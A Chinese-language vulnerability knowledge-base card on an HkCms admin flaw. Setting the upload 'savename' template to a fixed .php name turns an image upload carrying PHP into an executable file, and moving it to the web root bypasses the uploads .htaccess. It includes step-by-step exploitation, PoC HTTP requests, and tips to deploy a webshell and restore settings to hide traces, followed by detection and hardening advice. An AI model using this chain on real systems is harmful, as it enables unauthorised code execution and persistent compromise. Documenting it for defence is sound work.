---
id: web-generic-file-upload-hkcms-savename-config-fixed-php
title: HkCms 上传「保存格式」savename 配置写死 .php 文件名：原始扩展名校验失效，改保存目录绕过 uploads/.htaccess
type: scenario
domain: web
path: web/generic/file-upload
technique: hkcms-upload-savename-config-fixed-php-name
tags:
- php
- cms
- hkcms
- file-upload
- filename
- configuration
- htaccess
- rce
- admin
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-11'
verification:
  verified_by: V1058
  verified_at: '2026-12-11T02:58:23+08:00'
  notes: 已对照原文与20张图核对：savename=C:/Program Files/Git/uploads/{year}{month}{day}/1.php时1.jpg落盘为1.php(ext仍jpg)、uploads下403(.htaccess)、改/1.php落根目录后访问phpinfo均一致；dedup top候选为allow参数白名单绕过链，非同一链；原文未写版本未填affected_versions；产品名HkCms由cookies与页面标题佐证
url: /docs/web/generic/file-upload/web-generic-file-upload-hkcms-savename-config-fixed-php/
draft: false
kb_aliases:
- HkCms 保存格式 getshell
- savename 配置上传
- 上传文件名模板配置
- 1.php 保存格式
- 上传目录 .htaccess 绕过
- getFileName savename
---

## 一句话结论

HkCms 的上传接口只用上传文件的**原始扩展名**做黑名单（`cms.script_ext`）与白名单（`file_type`）校验，而最终落盘文件名由后台可配置的「保存格式」模板 `savename` 生成；管理员把 `savename` 改成 `/uploads/{year}{month}{day}/1.php` 后，上传一个内容为 PHP 代码、扩展名为 jpg 的图片即被保存为 `1.php`；若上传目录的 `.htaccess` 拒绝访问 html/php，再把 `savename` 改为 `/1.php` 存到 Web 根目录，即可直接访问执行，构成后台到 RCE 的完整链。

## 原理

- **校验与命名分离**：`upload()` 中先用 `$value->getOriginalExtension()` 对照 `cms.script_ext`（脚本后缀黑名单）并做 `fileExt => $this->config['file_type']` 白名单校验，随后 `$name = $this->getFileName($value)`；`getFileName()` 把配置里的 `savename` 模板（默认 `/uploads/{year}{month}{day}/{md5}{suffix}`）按 `{year}/{month}/{day}/{md5}/{sha1}/{random}/{suffix}` 变量替换生成最终路径。**落盘扩展名来自配置模板而非上传文件**，原始扩展名校验只约束了请求中的文件名，对最终文件名毫无约束。
- **配置可写**：后台「常规配置」编辑接口（`/admin.php/routine.config/edit.html`，`row[...]` 参数逐项写库）允许把 `savename` 改为任意模板串。一旦改为固定 `1.php`，所有上传文件都以 `.php` 后缀落地；上传的 jpg 内容（`<?php phpinfo();?>`）原样写入，Web 服务器按后缀交给 PHP 解析。
- **落盘位置由模板决定**：`$value->move(dirname(public_path().$name), $name)` 以 `public_path()` 加 `savename` 拼接目标路径。默认带 `/uploads/` 前缀；把模板改为 `/1.php` 即落到站点根目录。
- **.htaccess 的边界与绕过**： uploads 目录下存在 `.htaccess`：
  ```apache
  <FilesMatch \.(?i:html|php)$>
    Order allow,deny
    Deny from all
  </FilesMatch>
  ```
  它拒绝访问 uploads 下的 html/php 文件（第一次上传的 `/uploads/20250307/1.php` 访问返回 403）。但这只是**目录级**防护：把 `savename` 的保存目录改到 uploads 之外（如站点根 `/1.php`），不受该 .htaccess 约束，上传后直接请求即执行。
- **为什么成立**：管理面把“文件名生成规则”当作可配置项，且未对生成结果的扩展名做二次校验；脚本执行防护又被寄托在可绕过的目录级 .htaccess 上，两层防护在同一后台权限下都能被修改。
- **响应回显**：上传响应 JSON 会返回 `path`（如 `"/uploads/20250307/1.php"`）与 `ext`（`"jpg"`，原始扩展名）——path 与 ext 不一致即是该缺陷的直接信号。

## 触发条件

- 攻击者已获得后台管理员会话（可访问常规配置编辑与上传接口）。
- 后台配置中存在可编辑的 `savename`（保存格式）模板，保存后即时生效。
- 上传接口对原始扩展名放行目标文件（如 jpg），且落盘内容不被重编码/加水印覆盖（图片水印仅在 mime 为图片且水印开启时触发，本例未生效）。
- 目标目录可写且 Web 服务器按后缀解析 PHP；目标目录无 `open_basedir`/`disable_functions` 等额外限制。

## 利用步骤

1. **确认上传与配置入口**：登录后台，找到上传接口（`/admin.php/common/upload`）与常规配置编辑接口（`/admin.php/routine.config/edit.html`）。
2. **设置保存格式**：把 `savename` 改为 `/uploads/{year}{month}{day}/1.php` 保存；上传一个 `1.jpg`，请求体为 `<?php phpinfo();?>`；响应 `path` 变为 `/uploads/20250307/1.php`（`ext` 仍为 jpg）。
3. **验证 .htaccess 限制**：直接访问 `/uploads/20250307/1.php` 返回 403（uploads 目录 .htaccess 拒绝 html/php）。
4. **移位绕过**：把 `savename` 改为 `/1.php`（存到站点根目录），再次上传同样内容，文件落为根目录 `/1.php`。
5. **执行**：访问 `http://<target>/1.php`，PHP 代码执行（phpinfo/命令输出）。
6. **升级利用**：换成 webshell 或命令执行代码，持久化控制；按需恢复配置降低痕迹。

## PoC

```http
POST /admin.php/routine.config/edit.html HTTP/1.1
Host: <target>
Cookie: <admin session>
Content-Type: application/x-www-form-urlencoded

row[savename]=/uploads/{year}{month}{day}/1.php
```

```http
POST /admin.php/common/upload HTTP/1.1
Host: <target>
Cookie: <admin session>
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryX

------WebKitFormBoundaryX
Content-Disposition: form-data; name="files[]"; filename="1.jpg"
Content-Type: image/jpeg

<?php phpinfo();?>
------WebKitFormBoundaryX--
```

```text
# 响应 path 已变为 php，但 ext 仍是 jpg
{"code":200,"data":[{"ext":"jpg","path":"/uploads/20250307/1.php",...}]}

# uploads 下访问被 .htaccess 拒绝（403），改装到根目录后：
row[savename]=/1.php   -> 上传落为 /1.php -> GET /1.php 执行 phpinfo
```

说明：原文在本地环境完整复现两步（先在 uploads 下 403，再把保存格式改为 `/1.php` 后访问成功）；验证载荷为 phpinfo。

## 变体与关联

- **同类“配置即权限”**：后台可编辑上传类型白名单直接追加 php，见 [[web-generic-file-upload-admin-upload-type-setting-append-php]]；本卡是文件名生成模板可编辑 + 原始扩展名校验与落盘名分离的形态，两者互补。
- **固定名的副作用**：`/1.php` 会被后续上传覆盖，实战可用 `{md5}.php` 生成唯一名，或用 `{year}{month}{day}` 分目录。
- **.htaccess 绕过变体**：改写 uploads 的 .htaccess、用嵌套目录/大小写/多后缀、换到未受限目录（本卡做法）；Apache 配置不同（AllowOverride None）时 .htaccess 本身不生效。
- **关联**：上传相关绕过总览见 [[web-generic-file-upload-user-controlled-filename-webshell]]；解析配置类绕过见 [[web-php-htaccess-engine-off-source-disclosure]]（反向场景）。
- **边界**：savename 不可编辑、配置保存需重启/清缓存且无法触发、上传目录与可执行目录强制隔离（如脚本解析只在指定目录且 uploads 外目录不可写）、图片内容被重编码（水印/二次压缩）破坏 PHP 代码时链失败。

## 检测与防御

- **配置监控**：审计 `savename`/上传路径配置的变更，出现 `.php` 字面量或指向 Web 根目录即告警；配置项应限定为不含扩展名的模板并校验生成结果。
- **代码修复**：对生成后的最终文件名扩展名做白名单校验（与原始扩展名同源校验）；落盘目录强制限定在上传目录内，禁止 `savename` 控制目录前缀。
- **服务器加固**：上传目录在 Web 服务器层（非 .htaccess）禁止脚本执行（如 Nginx `location` 不转发 PHP、Apache `<Directory>` 移除 handler），使目录级 .htaccess 失效时仍有兜底；上传内容重编码/剥离元数据。
- **检测**：上传日志中原始扩展名与落盘扩展名不一致（jpg→php）；后台配置与上传行为时间紧邻；随后出现对新增 php 路径的请求。
- **响应**：删除落盘脚本、还原配置、排查 webshell 使用与横向痕迹、轮换相关口令。
